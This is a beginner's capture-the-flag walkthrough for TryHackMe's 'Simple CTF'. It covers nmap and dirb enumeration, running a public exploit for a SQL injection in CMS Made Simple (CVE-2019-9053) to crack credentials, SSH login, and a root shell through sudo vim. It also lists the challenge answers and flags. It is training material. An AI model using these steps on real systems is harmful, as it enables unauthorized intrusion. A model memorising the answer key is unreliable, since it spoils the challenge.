# Summary

This write-up documents the step-by-step approach to solving the "Simple CTF" challenge on TryHackMe, created by MrSeth6797 and l000g1c. The challenge involves reconnaissance, exploitation of a SQL injection vulnerability, and privilege escalation to obtain both user and root flags.

## Introduction

Simple CTF is an entry-level capture the flag challenge designed to introduce beginners to fundamental cybersecurity concepts including port scanning, vulnerability identification, exploitation, and privilege escalation techniques. It created by [MrSeth6797](https://tryhackme.com/p/MrSeth6797) and [l000g1c](https://tryhackme.com/p/l000g1c)

## Reconnaissance

Initial reconnaissance was performed using Nmap to identify open ports and services on the target machine:

```bash
nmap -A [TARGET_IP]
```

The scan revealed three open ports:

- Port 21: vsftpd 3.0.3 (FTP service)
- Port 80: Apache httpd 2.4.10 (Web server)
- Port 2222: OpenSSH 7.2p2 (SSH server on non-standard port)

![image.png](attachment:439e0e9b-0665-485f-b4a9-d8f87c00f4ba:image.png)

### **QUESTION 1: How many services are running under port 1000?**

Answer: 2

### QUESTION 2: What is running on the higher port?

Answer: SSH

## Web Enumeration

After identifying the web server on port 80, directory enumeration was conducted using dirb:

```bash
dirb http://[TARGET_IP]
```

![image.png](attachment:e204531c-f26c-4573-b1a7-614a997c20d7:image.png)

The enumeration revealed a directory named '/simple' hosting a content management system identified as **CMS Made Simple version 2.2.8**.

![image.png](attachment:5f84615d-ad87-4217-8d11-4586d7aa8bcf:0edef238-1e2c-42fe-b51b-459685244b2f.png)

Vulnerability Identification

Research on Exploit Database identified a SQL injection vulnerability affecting CMS Made Simple 2.2.8:

- CVE: CVE-2019-9053
- Vulnerability Type: SQL Injection

![image.png](attachment:7f9141ff-60d2-4afc-a196-545c79dd6f72:image.png)

### QUESTION 4: What's the CVE you're using against the application?

Answer: CVE-2019-9053

### QUESTION 4: To what kind of vulnerability is the application vulnerable?

Answe: SQLI

## Exploitation

The SQL injection vulnerability was exploited using a Python script:

```bash
python2 CVE-2019-9053.py -u http://[TARGET_IP]/simple/ --crack -w /usr/share/wordlists/rockyou.txt
```

The script successfully extracted the following information:

- Username: mitch
- Email: [admin@admin.com](mailto:admin@admin.com)
- Password: secret

![image.png](attachment:f4506e08-8b8d-4968-9108-2cdd2cd23fbd:image.png)

**NOTE:** Remember to use python2 to run the script and if you run into an error:

Traceback (most recent call last): 

File "[exploit.py](http://exploit.py/)", line 12, in <module> 

 from termcolor import colored 

ImportError: No module named termcolor

You can use the command:

pip2 install termcolor

If you still can’t install termcolor delete the following things from the script

from termcolor import colored
from termcolor import cprint

Replace

cprint(output,'green', attrs=['bold'])
cprint('[*] Try: ' + value, 'red', attrs=['bold'])

print colored("[*] Now try to crack password")

With:

print(output)
print("[*] Try: " + value)

print("[*] Now try to crack password")

That should fix the issue

After running the script, a few details showed which were:

Salt for password found: 1dac0d9***fa6bb2

[+] Username found: mitch

[+] Email found: admin@admin.com

[+] Password found: 0c01f4468b*****a84c7eb73846e8d96

[+] Password cracked: ******

![image.png](attachment:fffddcc9-61d5-4c0b-aee3-700d6127f1b8:image.png)

### QUESTION 5: What’s the password?

Answer: secret

## Initial Access

Using the credentials obtained from the SQL injection, SSH access was established:

```bash
ssh mitch@[TARGET_IP] -p 2222
```

After successfully logging in, the user flag was located and retrieved.

![image.png](attachment:670384ac-5094-4836-80c2-50e1e3a66414:image.png)

And boom we are in

### QUESTION 5: Where can you login with the details obtained?

Answer: SSH

![image.png](attachment:2e6089f9-0db8-4e03-bd82-5102b9353b70:image.png)

### QUESTION 6: What's the user flag?

Answer: G00d j0b, keep up!

![image.png](attachment:d5a937e3-2c98-4945-897e-d631ebc3814c:image.png)

### QUESTION 7: Is there any other user in the home directory? What's its name?

Answer: sunbath

## Privilege Escalation

Privilege escalation was performed by checking the sudo permissions of the user:

```bash
sudo -l
```

The output revealed that the user could run vim as root without a password. This was leveraged to spawn a privileged shell using GTFObins technique:

```bash
sudo vim -c ':!/bin/sh'
```

With root access obtained, the root flag was successfully retrieved, you can obtain the shell by visiting [**GTFOBINS**](https://gtfobins.github.io/gtfobins/vim/#sudo).

![image.png](attachment:29e55770-b903-496b-881e-80c738a09051:image.png)

### QUESTION 8: What can you leverage to spawn a privileged shell?

Answer: vim

![image.png](attachment:e32cc7da-852a-4e58-8083-2f2ce140d3a7:image.png)

Now that we have escalated our privilege, let’s get the other flag.

![image.png](attachment:031873ac-0bf7-4dbf-9980-019a9b266660:image.png)

### QUESTION 9: What's the root flag?

Answer: W3ll d0n3. You made it!

# Conclusion

This challenge demonstrated a complete penetration testing workflow:

- Reconnaissance with Nmap
- Directory enumeration with dirb
- Vulnerability identification (SQL injection in CMS Made Simple)
- Exploitation to obtain credentials
- Initial access via SSH
- Privilege escalation using vim with sudo permissions

The successful completion of this CTF required applying fundamental security concepts and tools commonly used in penetration testing scenarios.
